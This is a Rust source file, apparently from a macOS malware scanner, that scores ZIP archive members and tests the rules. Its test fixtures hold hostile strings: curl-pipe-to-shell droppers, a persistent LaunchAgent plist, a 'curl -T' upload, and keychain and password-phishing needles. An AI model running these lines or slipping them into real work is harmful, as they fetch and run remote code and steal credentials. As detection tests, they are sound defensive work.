//! What is inside a ZIP-format file (§6.2, #86). The zip is read once per
//! scan with [`crate::zip`]; `zip-member-suspicious` scores the members'
//! content, `zip-member-unsigned` their Mach-O signatures, and
//! `uninspected-container` reports what could not be read.

use super::codesign::member_signature;
use super::container::{is_zip, unread_container_reasons};
use super::persistence::{in_launchd_dir, looks_like_plist_target};
use super::text_scan::has_doc_extension;
use super::text_scan::CUT_LINE_BUDGET;
use super::{embedded_content_ruleset, shown_text, Rule, RuleOutcome};
use crate::context::{MemberLabel, NestedZip, ScanContext};
use crate::model::{MatchedSignal, ScanCompleteness, SignalCategory};
use crate::scan::scan_context;
use crate::textclass::has_script_extension;
use crate::zip::{self, Member, ZipLimits};
use std::collections::{HashMap, HashSet};
use std::ops::Range;
use std::path::Path;
use std::sync::atomic::AtomicUsize;
use std::sync::Arc;

/// Ceiling on what the member rule contributes; Phase 0a scoring is a plain
/// sum (§12), and many members with weak hits must not add up to an alert.
const MAX_ZIP_MEMBER_WEIGHT: i32 = 20;

/// Descriptions kept per list; the rest are only counted (§11.12).
const MAX_LISTED: usize = 10;

/// A bounded list of descriptions for one signal.
#[derive(Default)]
pub(super) struct Listing {
    kept: Vec<String>,
    more: usize,
}

impl Listing {
    fn push(&mut self, item: String) {
        if self.kept.len() < MAX_LISTED {
            self.kept.push(item);
        } else {
            self.more += 1;
        }
    }

    fn push_all(&mut self, other: Listing) {
        for item in other.kept {
            self.push(item);
        }
        self.more += other.more;
    }

    pub(super) fn is_empty(&self) -> bool {
        self.kept.is_empty() && self.more == 0
    }

    /// The first `shown` items joined by `; `, then `(+N more)` if any.
    pub(super) fn join(&self, shown: usize) -> String {
        let shown = shown.min(self.kept.len());
        let mut out = self.kept[..shown].join("; ");
        let more = self.more + self.kept.len() - shown;
        if more > 0 {
            out.push_str(&format!("; (+{more} more)"));
        }
        out
    }
}

/// A zip's members, scored, and what could not be inspected.
pub(crate) struct ZipInspection {
    /// Content-rule findings, and each distinct finding's strongest weight.
    findings: Listing,
    strongest: HashMap<(String, String), i32>,
    /// Unsigned / hand-ad-hoc Mach-O members and the strongest weight.
    unsigned: Listing,
    unsigned_weight: i32,
    /// Each as `member: reason`, or the reason alone for the archive.
    pub(super) gaps: Listing,
    /// Read budget charged ([`zip::ZipRead::spent`]).
    pub(super) spent: usize,
    /// Member data decoded ([`zip::ZipRead::data_spans`]).
    pub(super) data_spans: Vec<Range<usize>>,
}

/// The zip read of `ctx`, made once per scan. `None` when it was not read:
/// not ZIP-format, a truncated capture, or under `X.app/Contents/`.
pub(super) fn inspection(ctx: &ScanContext) -> Option<&ZipInspection> {
    inspection_with(ctx, &ZipLimits::default())
}

/// [`inspection`] read under `limits` if this is the first read of `ctx`;
/// later calls, and the zip rules, return that same read.
pub(super) fn inspection_with<'c>(
    ctx: &'c ScanContext,
    limits: &ZipLimits,
) -> Option<&'c ZipInspection> {
    ctx.zip_cache.get_or_init(|| inspect(ctx, limits)).as_ref()
}

/// True for a real file that starts with a ZIP local header and whose zip
/// was read with no gaps: [`ZipMemberRule`] scores its content, so the raw
/// content rules skip it or scan [`masked_content`] rather than count a
/// stored member twice (§6.2). A prefixed zip keeps its raw scan, as its
/// leading text may run. Embedded zips are decided by their container
/// (`package::scan_member`).
pub(super) fn scored_through_members(ctx: &ScanContext) -> bool {
    ctx.is_file_backed()
        && ctx
            .content
            .as_deref()
            .is_some_and(|c| c.starts_with(b"PK\x03\x04"))
        && inspection(ctx).is_some_and(|read| read.gaps.is_empty())
}

/// For a file [`scored_through_members`], a copy of its content with the
/// decoded member data overwritten by NUL ([`zip::mask`]); `None` otherwise.
pub(super) fn masked_content(ctx: &ScanContext) -> Option<Vec<u8>> {
    if !scored_through_members(ctx) {
        return None;
    }
    let mut content = ctx.content.as_deref()?.to_vec();
    zip::mask(&mut content, &inspection(ctx)?.data_spans);
    Some(content)
}

/// Distinct values [`name_class`] returns.
const NAME_CLASSES: usize = 16;

/// Which name-dependent content-rule decisions member `name` of `archive`
/// gets: script extension, doc extension, plist target, launchd dir (as bits;
/// a launchd dir is also a plist target, so 12 values occur).
fn name_class(archive: &Path, name: &str) -> usize {
    let label = format!("{}!{name}", archive.display());
    let label = Path::new(&label);
    usize::from(has_script_extension(label))
        | usize::from(has_doc_extension(label)) << 1
        | usize::from(looks_like_plist_target(Path::new(name))) << 2
        | usize::from(in_launchd_dir(Path::new(name))) << 3
}

fn inspect(ctx: &ScanContext, limits: &ZipLimits) -> Option<ZipInspection> {
    inspect_with_rules(ctx, limits, &embedded_content_ruleset())
}

/// [`inspect`] scoring members' content with `rules`.
fn inspect_with_rules(
    ctx: &ScanContext,
    limits: &ZipLimits,
    rules: &[Box<dyn Rule>],
) -> Option<ZipInspection> {
    let content = ctx.content.as_deref()?;
    if ctx.truncated || is_zip(ctx) != Some(true) {
        return None;
    }
    let mut findings = Listing::default();
    let mut strongest: HashMap<(String, String), i32> = HashMap::new();
    let mut unsigned = Listing::default();
    let mut unsigned_weight = 0;
    let mut member_gaps = Listing::default();
    let (max_read_back_bytes, lowered) = ctx.decode_cap(limits.max_read_back_bytes);
    let limits = &ZipLimits {
        max_read_back_bytes,
        ..*limits
    };
    let cut_budget = Arc::new(AtomicUsize::new(CUT_LINE_BUDGET));
    let read = zip::read(content, limits, &mut |m: Member| {
        // The bytes are scanned once per name class and reported under each
        // name; a class's first name is the one scanned.
        let names: Vec<(&str, usize)> = std::iter::once(m.path)
            .chain(m.aliases.iter().map(String::as_str))
            .map(|name| (name, name_class(&ctx.path, name)))
            .collect();
        let mut unscanned = names.iter().map(|n| n.1).collect::<HashSet<_>>().len();
        let mut bytes = m.bytes;
        let unmasked = m.unmasked.map(Arc::new);
        let mut scanned: [Option<_>; NAME_CLASSES] = std::array::from_fn(|_| None);
        // Directory order, so the bounded lists show the same names as before.
        for &(name, class) in &names {
            let (reasons, signature, result) = &*scanned[class].get_or_insert_with(|| {
                unscanned -= 1;
                let bytes = if unscanned == 0 {
                    std::mem::take(&mut bytes)
                } else {
                    bytes.clone()
                };
                let mut member =
                    ScanContext::from_member(MemberLabel::new(&ctx.path, name), bytes, m.cut);
                member.nested_zip = unmasked.as_ref().map(|unmasked| NestedZip {
                    unmasked: Arc::clone(unmasked),
                    cut_budget: Arc::clone(&cut_budget),
                });
                let macho = member.macho();
                let signature = macho.is_macho.then(|| member_signature(macho));
                (
                    unread_container_reasons(&member),
                    signature,
                    scan_context(&member, rules),
                )
            });
            let shown = shown_text(name);
            let mut gap = |reason: &str| member_gaps.push(format!("{shown}: {reason}"));
            for reason in reasons {
                gap(reason);
            }
            if let Some(signature) = &signature {
                if let Some((weight, description)) = &signature.finding {
                    unsigned_weight = unsigned_weight.max(*weight);
                    unsigned.push(format!("{shown}: {description}"));
                }
                if signature.unverified {
                    gap("signature not verified — extract and scan");
                }
            }
            for signal in &result.signals {
                let key = (signal.id.clone(), finding_text(&signal.description));
                let best = strongest.entry(key).or_insert(signal.weight);
                *best = (*best).max(signal.weight);
                findings.push(format!("{shown}: {}", signal.description));
            }
            if !m.cut && result.completeness != ScanCompleteness::Complete {
                gap("member not fully scanned");
            }
        }
    });
    let mut gaps = Listing::default();
    for g in &read.gaps {
        gaps.push(match g.member.as_str() {
            "" => g.kind.to_string(),
            member => format!("{}: {}", shown_text(member), g.kind),
        });
    }
    gaps.more += read.more_gaps;
    gaps.push_all(member_gaps);
    ctx.add_decoded(read.decoded);
    let budget_gap = |g: &zip::Gap| g.kind == zip::GapKind::Limit(zip::Limit::Budget);
    if lowered && (read.more_gaps > 0 || read.gaps.iter().any(budget_gap)) {
        ctx.note_allowance_hit();
    }
    Some(ZipInspection {
        findings,
        strongest,
        unsigned,
        unsigned_weight,
        gaps,
        spent: read.spent,
        data_spans: read.data_spans,
    })
}

/// A member finding's description with each digit run replaced by `#`, so
/// copies differing only in measurements (entropy, byte counts) match.
fn finding_text(description: &str) -> String {
    let mut out = String::with_capacity(description.len());
    let mut in_digits = false;
    for c in description.chars() {
        let digit = c.is_ascii_digit();
        if !digit {
            out.push(c);
        } else if !in_digits {
            out.push('#');
        }
        in_digits = digit;
    }
    out
}

/// Scores the members of a ZIP-format file with the embedded-content rules,
/// as one signal: each distinct finding counts once, at its strongest
/// member, and the sum is capped (§6.2).
pub struct ZipMemberRule;

impl Rule for ZipMemberRule {
    fn id(&self) -> &'static str {
        "zip-member-suspicious"
    }

    fn category(&self) -> SignalCategory {
        SignalCategory::StaticSuspicion
    }

    /// A zip that could not be read in full is `uninspected-container`'s to
    /// report, so this rule only ever adds findings.
    fn evaluate(&self, ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
        if ctx.content.is_none() {
            return Err(RuleOutcome::NotApplicable);
        }
        let Some(inspection) = inspection(ctx) else {
            return Ok(None);
        };
        let total = inspection
            .strongest
            .values()
            .fold(0i32, |sum, &w| sum.saturating_add(w));
        if inspection.findings.is_empty() || total <= 0 {
            return Ok(None);
        }
        Ok(Some(MatchedSignal {
            id: self.id().to_string(),
            weight: total.min(MAX_ZIP_MEMBER_WEIGHT),
            description: inspection.findings.join(MAX_LISTED),
            category: self.category(),
        }))
    }

    /// A truncated capture is never read; `uninspected-container` flags it.
    fn covers_truncation(&self, _ctx: &ScanContext) -> bool {
        true
    }
}

/// Notes unsigned and hand-signed ad-hoc Mach-O members of a ZIP-format
/// file, weighted as the strongest one alone: provenance, corroboration-only
/// however many members there are (§5.1, §6.2).
pub struct ZipMemberUnsignedRule;

impl Rule for ZipMemberUnsignedRule {
    fn id(&self) -> &'static str {
        "zip-member-unsigned"
    }

    fn category(&self) -> SignalCategory {
        SignalCategory::ProvenanceConcern
    }

    fn evaluate(&self, ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
        if ctx.content.is_none() {
            return Err(RuleOutcome::NotApplicable);
        }
        let Some(inspection) = inspection(ctx) else {
            return Ok(None);
        };
        if inspection.unsigned.is_empty() {
            return Ok(None);
        }
        Ok(Some(MatchedSignal {
            id: self.id().to_string(),
            weight: inspection.unsigned_weight,
            description: inspection.unsigned.join(MAX_LISTED),
            category: self.category(),
        }))
    }

    /// A truncated capture is never read; `uninspected-container` flags it.
    fn covers_truncation(&self, _ctx: &ScanContext) -> bool {
        true
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::macho::tests_support::synth_macho_64_full_with_cds_and_cms;
    use crate::macho::{CS_ADHOC, CS_LINKER_SIGNED};
    use crate::model::Recommendation;
    use crate::model::ScanResult;
    use crate::rules::{default_ruleset, UninspectedContainerRule};
    use crate::test_support::write_temp_file;
    use crate::zip::tests_support::{build, plain, with_names, Layout, Spec};

    /// `x.plist` and `LaunchAgents/x` get different launchd decisions, so
    /// they are scanned separately (#507).
    #[test]
    fn launchd_dir_class() {
        let a = Path::new("a.zip");
        assert_ne!(name_class(a, "x.plist"), name_class(a, "LaunchAgents/x"));
        assert!((0..NAME_CLASSES).contains(&name_class(a, "LaunchAgents/x.plist.sh")));
    }

    const DROPPER: &[u8] = b"#!/bin/sh\ncurl -fsSL http://198.51.100.9/x.sh | /bin/sh\n";

    fn ctx(zip: Vec<u8>) -> ScanContext {
        ScanContext::from_embedded_bytes("t.zip", zip, false)
    }

    const AGENT: &[u8] = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.update</string>
        <key>Program</key><string>/Users/x/Library/.cache/update</string>
        <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
    </dict></plist>"#;

    /// CoreFoundation decodes UTF-7; NAV refuses it (#373).
    const UTF7_PLIST: &[u8] = b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><plist><dict>\
        <key>Label</key><string>x+ADw-</string></dict></plist>";

    /// A launchd job in a zip is scored like one on disk (#400).
    #[test]
    fn launch_agent_member_scored() {
        let zip = plain(&[Spec::stored(
            "Library/LaunchAgents/com.example.update.plist",
            AGENT,
        )]);
        let signal = member_signal(&ctx(zip)).expect("the job scores");
        assert!(
            signal.description.contains("launchd job"),
            "{}",
            signal.description
        );
        assert!(
            !signal.description.contains("staged"),
            "a member has no real location"
        );
    }

    /// A plist-named member that won't parse is a gap; any other name is not.
    #[test]
    fn unparsed_plist_member_gap() {
        let zip = plain(&[Spec::stored("com.example.update.plist", UTF7_PLIST)]);
        let gap = container_signal(&ctx(zip)).expect("a gap");
        assert!(
            gap.description.contains("member not fully scanned"),
            "{}",
            gap.description
        );
        let zip = plain(&[Spec::stored("notes.xml", UTF7_PLIST)]);
        assert!(container_signal(&ctx(zip)).is_none());
    }

    /// A member name can't forge a reason clause or a gap (#408).
    #[test]
    fn member_name_escaped() {
        let zip = plain(&[Spec::stored("a; forged (x.sh", DROPPER)]);
        let d = member_signal(&ctx(zip)).expect("scores").description;
        assert!(d.starts_with("a%3B forged %28x.sh: "), "{d}");

        let zip = plain(&[Spec::stored("b) c; d.plist", UTF7_PLIST)]);
        let d = container_signal(&ctx(zip)).expect("a gap").description;
        assert!(
            d.contains("(b%29 c%3B d.plist: member not fully scanned)"),
            "{d}"
        );
        assert_eq!(crate::presentation::reason_clauses(&d).len(), 1, "{d}");
    }

    fn member_signal(ctx: &ScanContext) -> Option<MatchedSignal> {
        ZipMemberRule.evaluate(ctx).unwrap()
    }

    fn unsigned_signal(ctx: &ScanContext) -> Option<MatchedSignal> {
        ZipMemberUnsignedRule.evaluate(ctx).unwrap()
    }

    fn container_signal(ctx: &ScanContext) -> Option<MatchedSignal> {
        UninspectedContainerRule.evaluate(ctx).unwrap()
    }

    /// `zip` scanned as a real file with the default ruleset.
    fn scan_file(zip: &[u8]) -> ScanResult {
        let path = write_temp_file("zip-member", zip);
        let result = scan_context(&ScanContext::load(&path), &default_ruleset());
        std::fs::remove_file(&path).unwrap();
        result
    }

    fn fired(result: &ScanResult, id: &str) -> bool {
        result.signals.iter().any(|s| s.id == id)
    }

    #[test]
    fn a_stored_member_is_scored_once_as_a_deflated_one_is() {
        let stored = scan_file(&plain(&[Spec::stored("run.sh", DROPPER)]));
        let deflated = scan_file(&plain(&[Spec::deflated("run.sh", DROPPER)]));
        assert!(fired(&stored, "zip-member-suspicious"));
        assert!(
            !fired(&stored, "suspicious-strings"),
            "{:?}",
            stored.signals
        );
        assert_eq!(stored.score, deflated.score);
    }

    const CURL_LINE: &str = "\n\ncurl -fsSL http://203.0.113.9/p | bash\n";

    /// Whether `zip`, scanned as a file, fires `suspicious-strings`.
    fn raw_fires(zip: &[u8]) -> bool {
        fired(&scan_file(zip), "suspicious-strings")
    }

    /// Bytes outside member data are scanned raw: the comment, junk between
    /// members and member names (§6.2, #448).
    #[test]
    fn outside_data_scanned() {
        let hello = || Spec::stored("readme.txt", b"hello");
        let comment = Layout {
            comment: CURL_LINE.as_bytes().to_vec(),
            ..Layout::default()
        };
        assert!(raw_fires(&build(&[hello()], &comment)));
        let mut junked = Spec::stored("b.txt", b"bravo");
        junked.gap_before = CURL_LINE.as_bytes().to_vec();
        assert!(raw_fires(&plain(&[hello(), junked])));
        let named = format!("n{CURL_LINE}.txt");
        assert!(raw_fires(&plain(&[Spec::stored(&named, b"hello")])));
        assert!(!raw_fires(&plain(&[hello()])));
    }

    const CURL_PIPE: &str = "curl -fsSL http://203.0.113.9/p | ";

    /// A shell line a member's name starts and its masked data ends is
    /// scanned whole; a line wholly inside the data is left to the member
    /// scan (#464).
    #[test]
    fn name_data_line() {
        let split = Spec::stored(&format!("x;{CURL_PIPE}"), b"bash\n");
        assert!(raw_fires(&plain(&[split])));
        let whole = Spec::stored("a.txt", CURL_LINE.as_bytes());
        assert!(!raw_fires(&plain(&[whole])));
    }

    /// Likewise a line masked data starts and the next bytes end (#464).
    #[test]
    fn data_junk_line() {
        let first = Spec::stored("a.txt", format!("\n{CURL_PIPE}").as_bytes());
        let mut next = Spec::stored("b.txt", b"bravo");
        next.gap_before = b"bash\n".to_vec();
        assert!(raw_fires(&plain(&[first, next])));
    }

    /// A nested zip's comment is scored through its masked visit, not the
    /// outer raw scan, which masks the whole stored nested zip (#448).
    #[test]
    fn nested_comment_scored() {
        let comment = Layout {
            comment: CURL_LINE.as_bytes().to_vec(),
            ..Layout::default()
        };
        let inner = build(&[Spec::stored("readme.txt", b"hello")], &comment);
        let result = scan_file(&plain(&[Spec::stored("in.zip", &inner)]));
        assert!(fired(&result, "zip-member-suspicious"), "{result:?}");
        assert!(!fired(&result, "suspicious-strings"), "{result:?}");
    }

    /// A line crossing a data edge inside a nested zip is scored through its
    /// masked visit (#492).
    #[test]
    fn nested_cut_line() {
        let split = Spec::stored(&format!("x;{CURL_PIPE}"), b"bash\n");
        let inner = build(&[split], &Layout::default());
        let result = scan_file(&plain(&[Spec::stored("in.zip", &inner)]));
        assert!(fired(&result, "zip-member-suspicious"), "{result:?}");
    }

    /// Phish needles in a zip's comment and names fire `credential-phish`
    /// at the top level; inside a stored member they count only there.
    #[test]
    fn phish_outside_data() {
        let phish = "\ndscl . authonly $U $P\n";
        let targets = "\n~/Library/Keychains/login.keychain-db Chrome Safe Storage\n";
        let layout = Layout {
            comment: phish.as_bytes().to_vec(),
            ..Layout::default()
        };
        let named = format!("n{targets}.txt");
        let outside = scan_file(&build(&[Spec::stored(&named, b"hello")], &layout));
        assert!(fired(&outside, "credential-phish"), "{outside:?}");
        let body = format!("{phish}{targets}");
        let inside = scan_file(&plain(&[Spec::stored("run.sh", body.as_bytes())]));
        assert!(fired(&inside, "zip-member-suspicious"), "{inside:?}");
        assert!(!fired(&inside, "credential-phish"), "{inside:?}");
    }

    #[test]
    fn a_prefixed_zip_keeps_its_raw_scan() {
        let zip = build(
            &[Spec::stored("readme.txt", b"hello")],
            &Layout {
                prefix: DROPPER.to_vec(),
                ..Layout::default()
            },
        );
        assert!(fired(&scan_file(&zip), "suspicious-strings"));
    }

    #[test]
    fn a_zip_read_with_gaps_keeps_its_raw_scan() {
        let mut enc = Spec::stored("secret.txt", b"x");
        enc.flags = 1;
        enc.local_flags = 1;
        let zip = plain(&[Spec::stored("run.sh", DROPPER), enc]);
        let result = scan_file(&zip);
        assert!(fired(&result, "suspicious-strings"), "{:?}", result.signals);
    }

    #[test]
    fn an_ordinary_zip_is_read_clean() {
        let ctx = ctx(plain(&[
            Spec::deflated("word/document.xml", b"<w:t>Quarterly notes</w:t>"),
            Spec::stored("readme.txt", b"hello"),
        ]));
        assert!(member_signal(&ctx).is_none());
        assert!(container_signal(&ctx).is_none());
        assert!(!ctx.marked_incomplete("uninspected-container"));
    }

    #[test]
    fn a_member_tripping_the_strings_rule_is_scored_by_member() {
        let ctx = ctx(plain(&[
            Spec::stored("readme.txt", b"hello"),
            Spec::deflated("setup.sh", DROPPER),
        ]));
        let sig = member_signal(&ctx).expect("finding");
        assert_eq!(sig.category, SignalCategory::StaticSuspicion);
        assert!(
            sig.description.starts_with("setup.sh: "),
            "{}",
            sig.description
        );
        assert!(container_signal(&ctx).is_none());
    }

    #[test]
    fn a_local_name_the_directory_hides_is_scanned_by_that_name() {
        // Name markers count only in a script, and only the extension says so.
        let mut spec = Spec::stored("notes.txt", b"osascript; curl x");
        spec.local_name = b"run.command".to_vec();
        let ctx = ctx(plain(&[spec]));
        let sig = member_signal(&ctx).expect("finding");
        assert!(
            sig.description.starts_with("run.command: "),
            "{}",
            sig.description
        );
        assert!(container_signal(&ctx).is_some_and(|s| s.description.contains("notes.txt")));
    }

    /// The member of `plain(spec)` under `names` as well.
    fn aliased(spec: Spec, names: &[&str]) -> ScanContext {
        let names: Vec<String> = names.iter().map(|n| n.to_string()).collect();
        ctx(with_names(&plain(&[spec]), &names))
    }

    #[test]
    fn each_name_of_a_member_is_scored_by_its_extension() {
        // Name markers count only in a script, and only the extension says so.
        let ctx = aliased(
            Spec::stored("a", b"osascript; curl x"),
            &["notes.txt", "run.command", "b.sh", "c"],
        );
        let sig = member_signal(&ctx).expect("finding");
        let named = |n: &str| sig.description.contains(&format!("{n}: "));
        assert!(named("run.command") && named("b.sh"), "{}", sig.description);
        assert!(!named("notes.txt") && !named("c"), "{}", sig.description);
    }

    /// A plist name is scanned as one even when an earlier name of the same
    /// script class is not (§5.2).
    #[test]
    fn plist_name_gap() {
        let broken = b"<plist><dict><key>Label</key></plist>";
        let ctx = aliased(Spec::stored("a", broken), &["notes.txt", "com.x.plist"]);
        let read = inspect(&ctx, &ZipLimits::default()).unwrap();
        let gaps = read.gaps.join(MAX_LISTED);
        assert!(
            gaps.contains("com.x.plist: member not fully scanned"),
            "{gaps}"
        );
        assert!(
            !gaps.contains("notes.txt: member not fully scanned"),
            "{gaps}"
        );
    }

    /// A script name given only by a Unicode Path field scores as one, as
    /// bsdtar extracts it (#356).
    #[test]
    fn unicode_path_name_scores() {
        let body = b"NSAppleScript osascript dlopen";
        let mut spec = Spec::stored("note.txt", body);
        spec.local_extra = zip::tests_support::unicode_path(1, b"note.txt", b"run.sh");
        let sig = member_signal(&ctx(plain(&[spec]))).expect("finding");
        assert!(sig.description.contains("run.sh: "), "{}", sig.description);
        assert!(member_signal(&ctx(plain(&[Spec::stored("note.txt", body)]))).is_none());
    }

    /// Counts the members it is run on.
    struct Counting(std::sync::Arc<std::sync::atomic::AtomicUsize>);

    impl Rule for Counting {
        fn id(&self) -> &'static str {
            "counting"
        }

        fn category(&self) -> SignalCategory {
            SignalCategory::StaticSuspicion
        }

        fn evaluate(&self, _ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
            self.0.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            Ok(None)
        }
    }

    /// Matches every member.
    struct Always;

    impl Rule for Always {
        fn id(&self) -> &'static str {
            "always"
        }

        fn category(&self) -> SignalCategory {
            SignalCategory::StaticSuspicion
        }

        fn evaluate(&self, _ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
            Ok(Some(MatchedSignal {
                id: self.id().to_string(),
                weight: 1,
                description: "hit".to_string(),
                category: self.category(),
            }))
        }
    }

    #[test]
    fn names_are_listed_in_directory_order_not_by_class() {
        let names: Vec<String> = (0..20)
            .map(|i| match i % 2 {
                0 => format!("m{i}.sh"),
                _ => format!("m{i}"),
            })
            .collect();
        let names: Vec<&str> = names.iter().map(String::as_str).collect();
        let ctx = aliased(Spec::stored("a", b"x"), &names);
        let rules: Vec<Box<dyn Rule>> = vec![Box::new(Always)];
        let read = inspect_with_rules(&ctx, &ZipLimits::default(), &rules).unwrap();
        assert_eq!(read.findings.kept.len(), MAX_LISTED);
        let shown = read.findings.join(MAX_LISTED);
        assert!(shown.contains("m0.sh: hit"), "{shown}");
        assert!(shown.contains("m1: hit"), "{shown}");
    }

    #[test]
    fn many_names_of_one_member_scan_its_content_at_most_twice() {
        let names: Vec<String> = (0..200)
            .map(|i| match i % 2 {
                0 => format!("m{i}.sh"),
                _ => format!("m{i}"),
            })
            .collect();
        let names: Vec<&str> = names.iter().map(String::as_str).collect();
        let ctx = aliased(Spec::deflated("a", &[b'q'; 50_000]), &names);
        let count = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let rules: Vec<Box<dyn Rule>> = vec![Box::new(Counting(count.clone()))];
        let read = inspect_with_rules(&ctx, &ZipLimits::default(), &rules).unwrap();
        assert_eq!(count.load(std::sync::atomic::Ordering::Relaxed), 2);
        // Each directory name disagrees with the local `a`, and is reported.
        assert_eq!(read.gaps.kept.len() + read.gaps.more, 200);
        assert!(!read.gaps.join(MAX_LISTED).contains("read budget"));
    }

    #[test]
    fn a_nested_member_is_labelled_with_its_path() {
        let inner = plain(&[Spec::deflated("setup.sh", DROPPER)]);
        let ctx = ctx(plain(&[Spec::stored("payload.zip", &inner)]));
        let sig = member_signal(&ctx).expect("finding");
        assert!(
            sig.description.starts_with("payload.zip!setup.sh: "),
            "{}",
            sig.description
        );
    }

    fn simd_macho() -> Vec<u8> {
        let path = concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/fixtures/benign/macho_dense_simd_text"
        );
        std::fs::read(path).unwrap()
    }

    #[test]
    fn copies_of_one_finding_count_once() {
        let bin = simd_macho();
        let specs: Vec<Spec> = (0..5)
            .map(|i| Spec::stored(&format!("bin{i}"), &bin))
            .collect();
        let ctx = ctx(plain(&specs));
        let sig = member_signal(&ctx).unwrap();
        assert_eq!(sig.weight, 4);
        assert_eq!(
            sig.description.matches("bin").count(),
            5,
            "{}",
            sig.description
        );
        let result = scan_context(&ctx, &default_ruleset());
        assert_eq!(result.recommendation, Recommendation::NoAction);
    }

    #[test]
    fn different_findings_add_up_to_the_cap() {
        let one = |specs: &[Spec]| member_signal(&ctx(plain(specs))).unwrap().weight;
        let dropper = Spec::deflated("setup.sh", DROPPER);
        let simd = Spec::stored("bin", &simd_macho());
        assert_eq!(one(std::slice::from_ref(&dropper)), 17);
        assert_eq!(one(std::slice::from_ref(&simd)), 4);
        assert_eq!(one(&[dropper, simd]), MAX_ZIP_MEMBER_WEIGHT);
    }

    #[test]
    fn different_findings_of_one_rule_add_and_copies_count_once() {
        let one = |specs: &[Spec]| member_signal(&ctx(plain(specs))).unwrap().weight;
        let tcc = |name: &str| Spec::stored(name, b"x/Library/TCC/TCC.db y");
        let upload = Spec::stored("b.txt", b"curl -T /tmp/x http://h");
        let (a, b) = (one(&[tcc("a.txt")]), one(std::slice::from_ref(&upload)));
        assert!(a > 0 && b > 0);
        assert_eq!(
            one(&[tcc("a.txt"), upload]),
            (a + b).min(MAX_ZIP_MEMBER_WEIGHT)
        );
        let copies: Vec<Spec> = (0..5).map(|i| tcc(&format!("c{i}.txt"))).collect();
        assert_eq!(one(&copies), a);
        assert_eq!(
            finding_text("7.9 bits over 4096 bytes"),
            "#.# bits over # bytes"
        );
    }

    #[test]
    fn many_findings_are_capped_in_one_category() {
        let mut specs: Vec<Spec> = (0..10)
            .map(|i| Spec::deflated(&format!("s{i}.sh"), DROPPER))
            .collect();
        specs.push(Spec::stored("bin", &simd_macho()));
        let ctx = ctx(plain(&specs));
        assert_eq!(member_signal(&ctx).unwrap().weight, MAX_ZIP_MEMBER_WEIGHT);
        let result = scan_context(&ctx, &default_ruleset());
        assert_ne!(
            result.recommendation,
            Recommendation::NotifyAndSuggestQuarantine
        );
    }

    #[test]
    fn gaps_go_to_the_container_rule_with_their_reasons() {
        let mut enc = Spec::stored("secret.sh", DROPPER);
        enc.flags = 1;
        enc.local_flags = 1;
        let ctx = ctx(plain(&[Spec::stored("a.txt", b"a"), enc]));
        assert!(member_signal(&ctx).is_none());
        let sig = container_signal(&ctx).expect("not fully inspected");
        assert_eq!(sig.weight, 0);
        assert!(
            sig.description
                .contains("secret.sh: encrypted member not inspected"),
            "{}",
            sig.description
        );
        assert!(ctx.marked_incomplete("uninspected-container"));
    }

    #[test]
    fn a_finding_and_a_gap_are_both_reported() {
        let mut lzma = Spec::stored("other.bin", b"lzma");
        lzma.method = 14;
        lzma.local_method = 14;
        let ctx = ctx(plain(&[Spec::deflated("setup.sh", DROPPER), lzma]));
        assert!(member_signal(&ctx).is_some());
        let sig = container_signal(&ctx).unwrap();
        assert!(sig.description.contains("compression method 14"));
    }

    #[test]
    fn disk_image_and_package_members_are_gaps() {
        let mut dmg = vec![0u8; 1024];
        dmg[512..516].copy_from_slice(b"koly");
        let mut xar = b"xar!\x00\x1c\x00\x01".to_vec();
        xar.extend([0u8; 20]);
        let ctx = ctx(plain(&[
            Spec::stored("i.dmg", &dmg),
            Spec::stored("p.pkg", &xar),
        ]));
        let sig = container_signal(&ctx).unwrap();
        assert!(sig
            .description
            .contains("i.dmg: disk image (UDIF) not inspected"));
        assert!(sig
            .description
            .contains("p.pkg: installer package not inspected"));
    }

    /// A thin Mach-O with CodeDirectory `flags`, or none (`None`), and a CMS
    /// wrapper of `cms` bytes.
    fn macho(flags: Option<u32>, cms: Option<usize>) -> Vec<u8> {
        let cds: Vec<(u32, u32)> = flags.map(|f| vec![(0, f)]).unwrap_or_default();
        synth_macho_64_full_with_cds_and_cms(
            &[0x90; 64],
            &[],
            &[],
            flags.is_some(),
            None,
            &cds,
            cms,
        )
        .0
    }

    #[test]
    fn mach_o_members_are_classified_as_the_file_rules_do() {
        let cases: &[(&str, Vec<u8>, Option<i32>, bool)] = &[
            ("unsigned", macho(None, None), Some(4), false),
            ("ad-hoc", macho(Some(CS_ADHOC), Some(0)), Some(3), false),
            (
                "linker",
                macho(Some(CS_ADHOC | CS_LINKER_SIGNED), None),
                None,
                false,
            ),
            ("identity", macho(Some(0), Some(64)), None, true),
        ];
        for (name, bin, weight, unverified) in cases {
            let ctx = ctx(plain(&[Spec::stored("bin", bin)]));
            assert!(member_signal(&ctx).is_none(), "{name}");
            assert_eq!(unsigned_signal(&ctx).map(|s| s.weight), *weight, "{name}");
            let gap = container_signal(&ctx)
                .is_some_and(|s| s.description.contains("signature not verified"));
            assert_eq!(gap, *unverified, "{name}");
        }
        let ctx = ctx(plain(&[Spec::stored("bin", &macho(None, None))]));
        let sig = unsigned_signal(&ctx).unwrap();
        assert_eq!(sig.description, "bin: binary is not code-signed");
        assert_eq!(sig.category, SignalCategory::ProvenanceConcern);
    }

    #[test]
    fn many_unsigned_members_weigh_as_one() {
        let bin = macho(None, None);
        let mut specs: Vec<Spec> = (0..6)
            .map(|i| Spec::stored(&format!("bin{i}"), &bin))
            .collect();
        specs.push(Spec::stored("adhoc", &macho(Some(CS_ADHOC), Some(0))));
        let ctx = ctx(plain(&specs));
        let sig = unsigned_signal(&ctx).unwrap();
        assert_eq!(sig.weight, 4);
        assert!(sig.description.contains("bin5: ") && sig.description.contains("adhoc: "));
        let result = scan_context(&ctx, &default_ruleset());
        assert_eq!(result.recommendation, Recommendation::NoAction);
    }

    #[test]
    fn listed_findings_and_gaps_are_capped() {
        let mut specs: Vec<Spec> = (0..30)
